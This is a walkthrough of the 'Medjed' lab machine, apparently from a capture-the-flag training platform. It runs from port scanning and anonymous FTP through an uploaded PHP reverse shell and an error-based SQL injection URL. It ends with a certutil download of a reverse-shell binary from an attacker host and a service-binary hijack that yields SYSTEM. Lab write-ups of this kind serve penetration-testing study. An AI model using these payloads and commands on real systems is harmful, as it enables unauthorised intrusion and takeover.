# Medjed

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.118.127
```

Open ports discovered:

- **135** — MSRPC (Microsoft Windows RPC)
    - `192.168.118.127 is 64-bit`
- **139** — NetBIOS SSN (Microsoft Windows netbios-ssn)
- **445** — SMB
- **3306** — MySQL
- **5040**
- **7680**
- **8000** — HTTP
    - Additional webpages:
        - http://192.168.118.127:8000/Contact-Us.html
        - http://192.168.118.127:8000/zzCMS.js
        - http://192.168.118.127:8000/Config-Wizard/wizard/SetAdmin.lsp
        - http://192.168.118.127:8000/photos.html
        - http://192.168.118.127:8000/red.txt
        - http://192.168.118.127:8000/rtl/
        - http://192.168.118.127:8000/theme/
        - http://192.168.118.127:8000/album/
        - http://192.168.118.127:8000/images/
        - http://192.168.118.127:8000/metaweblog/
        - http://192.168.118.127:8000/blog/
        - http://192.168.118.127:8000/introduction-to-photo-albums/
- **30021** — FTP (FileZilla ftpd 0.9.41 beta)
    - Anonymous login allowed
- **33033**
- **44330**
- **45332** — HTTP (Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1g PHP/7.3.23))
    - Additional webpages:
        - http://192.168.118.127:45332/phpInfo.php
- **45443** — HTTP (Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1g PHP/7.3.23))
    - Seems to be the same web pages as port **45332**
- **49664**
- **49665**
- **49666**
- **49667**
- **49668**
- **49669**

The NetBIOS scan on port **139** disclosed the following operating system information:

```
OS: Windows 10, Windows Server 2019, Windows Server 2016
OS version: '10.0'
OS release: '2004'
OS build: '19041'
```

No session could be established against the SMB service during enumeration:

- Could not establish null session: STATUS_ACCESS_DENIED
- Could not establish guest session: STATUS_LOGON_FAILURE

Performed `nmap` again with different flags for more detail:

```
nmap -sVC -p- -v -T4 -sT --open 192.168.118.127
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3306/tcp  open  mysql         MariaDB 10.3.24 or later (unauthorized)
5040/tcp  open  unknown
8000/tcp  open  http-alt      BarracudaServer.com (Windows)
|_http-server-header: BarracudaServer.com (Windows)
| http-webdav-scan:
|   Server Type: BarracudaServer.com (Windows)
|   WebDAV type: Unknown
|   Server Date: Thu, 10 Dec 2026 15:28:28 GMT
|_  Allowed Methods: OPTIONS, GET, HEAD, PROPFIND, PUT, COPY, DELETE, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Home
| fingerprint-strings:
|   FourOhFourRequest, Socks5:
|     HTTP/1.1 200 OK
|     Date: Thu, 10 Dec 2026 15:26:03 GMT
|     Server: BarracudaServer.com (Windows)
|     Connection: Close
|   GenericLines, GetRequest:
|     HTTP/1.1 200 OK
|     Date: Thu, 10 Dec 2026 15:25:58 GMT
|     Server: BarracudaServer.com (Windows)
|     Connection: Close
|   HTTPOptions, RTSPRequest:
|     HTTP/1.1 200 OK
|     Date: Thu, 10 Dec 2026 15:26:08 GMT
|     Server: BarracudaServer.com (Windows)
|     Connection: Close
|   SIPOptions:
|     HTTP/1.1 400 Bad Request
|     Date: Thu, 10 Dec 2026 15:27:10 GMT
|     Server: BarracudaServer.com (Windows)
|     Connection: Close
|     Content-Type: text/html
|     Cache-Control: no-store, no-cache, must-revalidate, max-age=0
|_    <html><body><h1>400 Bad Request</h1>Can't parse request<p>BarracudaServer.com (Windows)</p></body></html>
| http-methods:
|   Supported Methods: OPTIONS GET HEAD PROPFIND PUT COPY DELETE MOVE MKCOL PROPPATCH LOCK UNLOCK POST
|_  Potentially risky methods: PROPFIND PUT COPY DELETE MOVE MKCOL PROPPATCH LOCK UNLOCK
|_http-favicon: Unknown favicon MD5: FDF624762222B41E2767954032B6F1FF
30021/tcp open  ftp           FileZilla ftpd 0.9.41 beta
| ftp-syst:
|_  SYST: UNIX emulated by FileZilla
|_ftp-bounce: bounce working!
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -r--r--r-- 1 ftp ftp            536 Nov 03  2020 .gitignore
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 app
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 bin
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 config
| -r--r--r-- 1 ftp ftp            130 Nov 03  2020 config.ru
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 db
| -r--r--r-- 1 ftp ftp           1750 Nov 03  2020 Gemfile
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 lib
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 log
| -r--r--r-- 1 ftp ftp             66 Nov 03  2020 package.json
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 public
| -r--r--r-- 1 ftp ftp            227 Nov 03  2020 Rakefile
| -r--r--r-- 1 ftp ftp            374 Nov 03  2020 README.md
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 test
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 tmp
|_drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 vendor
33033/tcp open  unknown
| fingerprint-strings:
|   GenericLines:
|     HTTP/1.1 400 Bad Request
|   GetRequest, HTTPOptions:
|     HTTP/1.0 403 Forbidden
|     Content-Type: text/html; charset=UTF-8
|     Content-Length: 3102
|     <!DOCTYPE html>
|     <html lang="en">
|     <head>
|     <meta charset="utf-8" />
|     <title>Action Controller: Exception caught</title>
|     <style>
|     body {
|     background-color: #FAFAFA;
|     color: #333;
|     margin: 0px;
|     body, p, ol, ul, td {
|     font-family: helvetica, verdana, arial, sans-serif;
|     font-size: 13px;
|     line-height: 18px;
|     font-size: 11px;
|     white-space: pre-wrap;
|     pre.box {
|     border: 1px solid #EEE;
|     padding: 10px;
|     margin: 0px;
|     width: 958px;
|     header {
|     color: #F0F0F0;
|     background: #C52F24;
|     padding: 0.5em 1.5em;
|     margin: 0.2em 0;
|     line-height: 1.1em;
|     font-size: 2em;
|     color: #C52F24;
|     line-height: 25px;
|     .details {
|_    bord
44330/tcp open  ssl/unknown
|_ssl-date: 2026-12-10T15:28:56+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=server demo 1024 bits/organizationName=Real Time Logic/stateOrProvinceName=CA/countryName=US
| Issuer: commonName=demo CA/organizationName=Real Time Logic/stateOrProvinceName=CA/countryName=US
| Public Key type: rsa
| Public Key bits: 1024
| Signature Algorithm: md5WithRSAEncryption
| Not valid before: 2009-08-27T14:40:47
| Not valid after:  2019-08-25T14:40:47
| MD5:     3dd3 7bf7 464d a77b 6d04 f44c 154b 7563
| SHA-1:   3dc2 5fc6 a16f 1c51 8eee 45ce 80cf b35e 7f92 ebbe
|_SHA-256: 058d b093 c666 8f67 33df da17 a37b 75c2 15c1 49b9 3533 31ac a29c 8f20 49eb 402c
45332/tcp open  http          Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1g PHP/7.3.23)
|_http-server-header: Apache/2.4.46 (Win64) OpenSSL/1.1.1g PHP/7.3.23
|_http-title: Quiz App
| http-methods:
|   Supported Methods: HEAD GET POST OPTIONS TRACE
|_  Potentially risky methods: TRACE
45443/tcp open  http          Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1g PHP/7.3.23)
|_http-title: Quiz App
|_http-server-header: Apache/2.4.46 (Win64) OpenSSL/1.1.1g PHP/7.3.23
| http-methods:
|   Supported Methods: HEAD GET POST OPTIONS TRACE
|_  Potentially risky methods: TRACE
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
2 services unrecognized despite returning data. If you know the service/version, please submit the following fingerprints at https://nmap.org/cgi-bin/submit.cgi?new-service :
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port8000-TCP:V=7.991%I=7%D=12/10%Time=6B1AC486%P=x86_64-pc-linux-gnu%r(
SF:GenericLines,72,"HTTP/1\.1\x20200\x20OK\r\nDate:\x20Thu,\x2010\x20Dec\x
SF:202026\x2015:25:58\x20GMT\r\nServer:\x20BarracudaServer\.com\x20\(Windo
SF:ws\)\r\nConnection:\x20Close\r\n\r\n")%r(GetRequest,72,"HTTP/1\.1\x2020
SF:0\x20OK\r\nDate:\x20Thu,\x2010\x20Dec\x202026\x2015:25:58\x20GMT\r\nSer
SF:ver:\x20BarracudaServer\.com\x20\(Windows\)\r\nConnection:\x20Close\r\n
SF:\r\n")%r(FourOhFourRequest,72,"HTTP/1\.1\x20200\x20OK\r\nDate:\x20Thu,\
SF:x2010\x20Dec\x202026\x2015:26:03\x20GMT\r\nServer:\x20BarracudaServer\.
SF:com\x20\(Windows\)\r\nConnection:\x20Close\r\n\r\n")%r(Socks5,72,"HTTP/
SF:1\.1\x20200\x20OK\r\nDate:\x20Thu,\x2010\x20Dec\x202026\x2015:26:03\x20
SF:GMT\r\nServer:\x20BarracudaServer\.com\x20\(Windows\)\r\nConnection:\x2
SF:0Close\r\n\r\n")%r(HTTPOptions,72,"HTTP/1\.1\x20200\x20OK\r\nDate:\x20T
SF:hu,\x2010\x20Dec\x202026\x2015:26:08\x20GMT\r\nServer:\x20BarracudaServ
SF:er\.com\x20\(Windows\)\r\nConnection:\x20Close\r\n\r\n")%r(RTSPRequest,
SF:72,"HTTP/1\.1\x20200\x20OK\r\nDate:\x20Thu,\x2010\x20Dec\x202026\x2015:
SF:26:08\x20GMT\r\nServer:\x20BarracudaServer\.com\x20\(Windows\)\r\nConne
SF:ction:\x20Close\r\n\r\n")%r(SIPOptions,13C,"HTTP/1\.1\x20400\x20Bad\x20
SF:Request\r\nDate:\x20Thu,\x2010\x20Dec\x202026\x2015:27:10\x20GMT\r\nSer
SF:ver:\x20BarracudaServer\.com\x20\(Windows\)\r\nConnection:\x20Close\r\n
SF:Content-Type:\x20text/html\r\nCache-Control:\x20no-store,\x20no-cache,\
SF:x20must-revalidate,\x20max-age=0\r\n\r\n<html><body><h1>400\x20Bad\x20R
SF:equest</h1>Can't\x20parse\x20request<p>BarracudaServer\.com\x20\(Window
SF:s\)</p></body></html>");
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port33033-TCP:V=7.991%I=7%D=12/10%Time=6B1AC486%P=x86_64-pc-linux-gnu%r
SF:(GenericLines,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(GetReq
SF:uest,C76,"HTTP/1\.0\x20403\x20Forbidden\r\nContent-Type:\x20text/html;\
SF:x20charset=UTF-8\r\nContent-Length:\x203102\r\n\r\n<!DOCTYPE\x20html>\n
SF:<html\x20lang=\"en\">\n<head>\n\x20\x20<meta\x20charset=\"utf-8\"\x20/>
SF:\n\x20\x20<title>Action\x20Controller:\x20Exception\x20caught</title>\n
SF:\x20\x20<style>\n\x20\x20\x20\x20body\x20{\n\x20\x20\x20\x20\x20\x20bac
SF:kground-color:\x20#FAFAFA;\n\x20\x20\x20\x20\x20\x20color:\x20#333;\n\x
SF:20\x20\x20\x20\x20\x20margin:\x200px;\n\x20\x20\x20\x20}\n\n\x20\x20\x2
SF:0\x20body,\x20p,\x20ol,\x20ul,\x20td\x20{\n\x20\x20\x20\x20\x20\x20font
SF:-family:\x20helvetica,\x20verdana,\x20arial,\x20sans-serif;\n\x20\x20\x
SF:20\x20\x20\x20font-size:\x20\x20\x2013px;\n\x20\x20\x20\x20\x20\x20line
SF:-height:\x2018px;\n\x20\x20\x20\x20}\n\n\x20\x20\x20\x20pre\x20{\n\x20\
SF:x20\x20\x20\x20\x20font-size:\x2011px;\n\x20\x20\x20\x20\x20\x20white-s
SF:pace:\x20pre-wrap;\n\x20\x20\x20\x20}\n\n\x20\x20\x20\x20pre\.box\x20{\
SF:n\x20\x20\x20\x20\x20\x20border:\x201px\x20solid\x20#EEE;\n\x20\x20\x20
SF:\x20\x20\x20padding:\x2010px;\n\x20\x20\x20\x20\x20\x20margin:\x200px;\
SF:n\x20\x20\x20\x20\x20\x20width:\x20958px;\n\x20\x20\x20\x20}\n\n\x20\x2
SF:0\x20\x20header\x20{\n\x20\x20\x20\x20\x20\x20color:\x20#F0F0F0;\n\x20\
SF:x20\x20\x20\x20\x20background:\x20#C52F24;\n\x20\x20\x20\x20\x20\x20pad
SF:ding:\x200\.5em\x201\.5em;\n\x20\x20\x20\x20}\n\n\x20\x20\x20\x20h1\x20
SF:{\n\x20\x20\x20\x20\x20\x20margin:\x200\.2em\x200;\n\x20\x20\x20\x20\x2
SF:0\x20line-height:\x201\.1em;\n\x20\x20\x20\x20\x20\x20font-size:\x202em
SF:;\n\x20\x20\x20\x20}\n\n\x20\x20\x20\x20h2\x20{\n\x20\x20\x20\x20\x20\x
SF:20color:\x20#C52F24;\n\x20\x20\x20\x20\x20\x20line-height:\x2025px;\n\x
SF:20\x20\x20\x20}\n\n\x20\x20\x20\x20\.details\x20{\n\x20\x20\x20\x20\x20
SF:\x20bord")%r(HTTPOptions,C76,"HTTP/1\.0\x20403\x20Forbidden\r\nContent-
SF:Type:\x20text/html;\x20charset=UTF-8\r\nContent-Length:\x203102\r\n\r\n
SF:<!DOCTYPE\x20html>\n<html\x20lang=\"en\">\n<head>\n\x20\x20<meta\x20cha
SF:rset=\"utf-8\"\x20/>\n\x20\x20<title>Action\x20Controller:\x20Exception
SF:\x20caught</title>\n\x20\x20<style>\n\x20\x20\x20\x20body\x20{\n\x20\x2
SF:0\x20\x20\x20\x20background-color:\x20#FAFAFA;\n\x20\x20\x20\x20\x20\x2
SF:0color:\x20#333;\n\x20\x20\x20\x20\x20\x20margin:\x200px;\n\x20\x20\x20
SF:\x20}\n\n\x20\x20\x20\x20body,\x20p,\x20ol,\x20ul,\x20td\x20{\n\x20\x20
SF:\x20\x20\x20\x20font-family:\x20helvetica,\x20verdana,\x20arial,\x20san
SF:s-serif;\n\x20\x20\x20\x20\x20\x20font-size:\x20\x20\x2013px;\n\x20\x20
SF:\x20\x20\x20\x20line-height:\x2018px;\n\x20\x20\x20\x20}\n\n\x20\x20\x2
SF:0\x20pre\x20{\n\x20\x20\x20\x20\x20\x20font-size:\x2011px;\n\x20\x20\x2
SF:0\x20\x20\x20white-space:\x20pre-wrap;\n\x20\x20\x20\x20}\n\n\x20\x20\x
SF:20\x20pre\.box\x20{\n\x20\x20\x20\x20\x20\x20border:\x201px\x20solid\x2
SF:0#EEE;\n\x20\x20\x20\x20\x20\x20padding:\x2010px;\n\x20\x20\x20\x20\x20
SF:\x20margin:\x200px;\n\x20\x20\x20\x20\x20\x20width:\x20958px;\n\x20\x20
SF:\x20\x20}\n\n\x20\x20\x20\x20header\x20{\n\x20\x20\x20\x20\x20\x20color
SF::\x20#F0F0F0;\n\x20\x20\x20\x20\x20\x20background:\x20#C52F24;\n\x20\x2
SF:0\x20\x20\x20\x20padding:\x200\.5em\x201\.5em;\n\x20\x20\x20\x20}\n\n\x
SF:20\x20\x20\x20h1\x20{\n\x20\x20\x20\x20\x20\x20margin:\x200\.2em\x200;\
SF:n\x20\x20\x20\x20\x20\x20line-height:\x201\.1em;\n\x20\x20\x20\x20\x20\
SF:x20font-size:\x202em;\n\x20\x20\x20\x20}\n\n\x20\x20\x20\x20h2\x20{\n\x
SF:20\x20\x20\x20\x20\x20color:\x20#C52F24;\n\x20\x20\x20\x20\x20\x20line-
SF:height:\x2025px;\n\x20\x20\x20\x20}\n\n\x20\x20\x20\x20\.details\x20{\n
SF:\x20\x20\x20\x20\x20\x20bord");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

Port **33033** seems to be another web server.

Explored the FTP server on port **30021** — anonymous login is allowed:

```
ftp anonymous@192.168.118.127 -p 30021

ftp> ls -al
229 Entering Extended Passive Mode (|||49732|)
150 Connection accepted
-r--r--r-- 1 ftp ftp            536 Nov 03  2020 .gitignore
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 app
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 bin
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 config
-r--r--r-- 1 ftp ftp            130 Nov 03  2020 config.ru
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 db
-r--r--r-- 1 ftp ftp           1750 Nov 03  2020 Gemfile
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 lib
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 log
-r--r--r-- 1 ftp ftp             66 Nov 03  2020 package.json
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 public
-r--r--r-- 1 ftp ftp            227 Nov 03  2020 Rakefile
-r--r--r-- 1 ftp ftp            374 Nov 03  2020 README.md
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 test
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 tmp
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 vendor
```

Recursively downloaded all files and folders from the FTP server:

```
mkdir ftp
wget -r -np -nH --user="anonymous" ftp://192.168.118.127:30021
```

Explored `http://192.168.118.127:8000` — the request is redirected to the BarracudaDrive Config Wizard at `http://192.168.118.127:8000/Config-Wizard/wizard/SetAdmin.lsp`, where an administrator account was set up:

- E-Mail: `admin@admin.com`
- Admin username: `admin`
- Password: `admin1`
- Confirm password: `admin1`

Explored `http://192.168.118.127:8000/rtl/about.lsp` — the server is running BarracudaDrive version 6.5.

Searched online for a BarracudaDrive 6.5 vulnerability — the version is vulnerable to CVE-2020-23834 (Local Privilege Escalation). A PoC script was found at https://www.exploit-db.com/exploits/48789, which could be useful later on.

Explored `http://192.168.118.127:45332` — a Quiz App. The answers can be found at `view-source:http://192.168.118.127:45332/script.js`. Nothing special was found once the quiz was completed.

Explored `http://192.168.118.127:45332/phpinfo.php` — the page contains references to `C:\Users\Jerren\...`, which disclosed the `Jerren` user.

Explored `http://192.168.118.127:33033` — a list of other users was found:

- Evren Eagan
- Joe Webb
- Jerren Valon
- Kenneth Dooley
- Laura Lauer
- Christopher Mouser

Performed directory busting on `http://192.168.118.127:33033`:

```
feroxbuster -u http://192.168.118.127:33033/ -t 10 -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x "txt,html,php,asp,aspx,jsp" -k -e
...
200      GET      119l      187w     3708c http://192.168.118.127:33033/users/
200      GET       43l       78w     1523c http://192.168.118.127:33033/login
200      GET      725l     1230w    18286c http://192.168.118.127:33033/rails/info/routes
```

The results seem to be similar to the repository found on the FTP server.

Explored `http://192.168.118.127:33033/users/1` — it contains user details about Evren Eagan.

Explored `http://192.168.118.127:33033/users/0` — an error page was returned with `Couldn't find User with 'id'=0`. The extracted source was:

```
    # Use callbacks to share common setup or constraints between actions.
    def set_user
      @user = User.find(params[:id])
    end

    # Only allow a list of trusted parameters through.
```

SQL injection was attempted on this endpoint, but it did not appear to work.

Looked through the repository downloaded from the FTP server — Ruby on Rails version 5.1.3 was identified from the `Gemfile`. An online search confirmed that this version's implementation of the above code is not vulnerable to SQL injection:

```
No, @user = User.find(params[:id]) is not vulnerable to SQL injection in Ruby on Rails 5.1.3.
ActiveRecord automatically sanitizes and parameterizes inputs passed to .find. When a user submits a malicious payload (such as 1 OR 1=1), Rails treats the entire parameter as a single bound value rather than executable SQL syntax.

How Rails 5.1.3 Handles User.find(params[:id])

• Parameterized Queries. ActiveRecord binds params[:id] to a placeholder (SELECT "users".* FROM "users" WHERE "users"."id" = $1 LIMIT 1), ensuring the database engine never interprets the input as SQL commands.
• Type Casting. Because id is typically an integer primary key, Rails casts the incoming string parameter to an integer before querying (e.g., "1 OR 1=1".to_i becomes 1).
• Hash/Array Parameter Traps. Older Rails 3 versions had a known vulnerability (CVE-2012-2695) where passing a crafted hash or array via params[:id] could manipulate SQL queries. Rails 5.1.3 strips/handles nested parameters safely in .find and raises an ActiveRecord::RecordNotFound if an invalid structure is passed.
```

Explored `http://192.168.118.127:8000/fs/` — it appears to expose the filesystem of the entire `C:\` drive. Both `local.txt` and `proof.txt` were readable, indicating the account running the BarracudaDrive web server has high privileges. The `xampp` setup and web pages were found at `http://192.168.118.127:8000/fs/C/xampp/htdocs/` — these pages correspond to the Quiz App.

Uploaded a PHP reverse shell — PentestMonkey's PHP reverse shell did not work, so Ivan Sincek's was used instead.

Browsed to `http://192.168.118.127:45332/reverse_shell2.php` and caught the reverse shell with `penelope`:

```
C:\xampp\htdocs>whoami
medjed\jerren
```

Retrieved the `local.txt` flag:

```
C:\xampp\htdocs>cd C:\Users\Jerren\Desktop
C:\Users\Jerren\Desktop>type local.txt
5be6eb38733b78c7a55fb6c0b89ba579
```

### Alternative Initial Access — SQL injection in the Rails /slug endpoint

The `/slug` endpoint on the Ruby on Rails application (port **33033**) builds an SQL query by concatenating unsanitized user input: `sql = "SELECT username FROM users WHERE username = '" + params[:URL].to_s + "'"`. A single quote triggers a reflected MySQL error, confirming an error-based SQL injection. The first username and its password reminder are extracted by replacing the inner query with `SELECT username FROM users LIMIT 0,1` and `SELECT reminder FROM USERS LIMIT 0,1`, then used on the password reset page to reset the account password. After logging in, a modified `users_controller.rb` containing a bind shell payload (from [secjohn/ruby-shells](https://github.com/secjohn/ruby-shells/blob/master/shell.rb)) is uploaded through the Web File Server on port **44330**; submitting the "Update User" form triggers the `update` action and spawns a bind shell on port **5555**.

```
http://192.168.118.127:33033/slug?URL=%27%20AND%201=%20(SELECT%201%20FROM(SELECT%20COUNT(*),concat(0x3a,(SELECT%20username%20FROM%20users%20LIMIT%200,1),FLOOR(rand(0)*2))x%20FROM%20information_schema.TABLES%20GROUP%20BY%20x)a)--%20-
```

Credit: [Zeyu2001 — Medjed](https://pentesting.zeyu2001.com/proving-grounds/get-to-work/medjed)

## Privilege escalation

Located the BarracudaDrive service:

```
C:\Users\Jerren\Desktop>powershell "Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -eq 'Running'}"
...
bd                     Running "C:\bd\bd.exe"
```

According to https://www.exploit-db.com/exploits/48789, the `bd` service corresponds to BarracudaDrive.

Checked the `C:\bd\bd.exe` file permissions:

```
C:\Users\Jerren\Desktop>icacls C:\bd\bd.exe
C:\bd\bd.exe BUILTIN\Administrators:(I)(F)
             NT AUTHORITY\SYSTEM:(I)(F)
             BUILTIN\Users:(I)(RX)
             NT AUTHORITY\Authenticated Users:(I)(M)
```

The file is modifiable by `Authenticated Users`.

Performed binary hijacking of `C:\bd\bd.exe`:

```
C:\Users\Jerren\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/shells/rev_shell.exe rev_shell.exe

C:\Users\Jerren\Desktop>move C:\bd\bd.exe C:\bd\bd.exe.bak
C:\Users\Jerren\Desktop>move rev_shell.exe C:\bd\bd.exe
```

Tried restarting the `bd` service, but it could not be stopped:

```
C:\Users\Jerren\Desktop>powershell "Restart-Service bd"
Restart-Service : Service 'BarracudaDrive ( bd ) service (bd)' cannot be stopped due to the following error: Cannot
open bd service on computer '.'.
At line:1 char:1
+ Restart-Service bd
+ ~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : CloseError: (System.ServiceProcess.ServiceController:ServiceController) [Restart-Service
   ], ServiceCommandException
    + FullyQualifiedErrorId : CouldNotStopService,Microsoft.PowerShell.Commands.RestartServiceCommand
```

Checked the `StartMode` of `bd`:

```
powershell "Get-CimInstance -ClassName win32_service | Select Name, StartMode | Where-Object {$_.Name -like 'bd'}"

Name StartMode
---- ---------
bd   Auto
```

Restarted the machine and caught the reverse shell with `penelope`:

```
C:\Users\Jerren\Desktop>shutdown /r /t 0

# penelope
C:\WINDOWS\system32>whoami
nt authority\system
```

Retrieved the `proof.txt` flag:

```
C:\WINDOWS\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
05bdc837aac9115c2d1a7bbcb52e6560
```
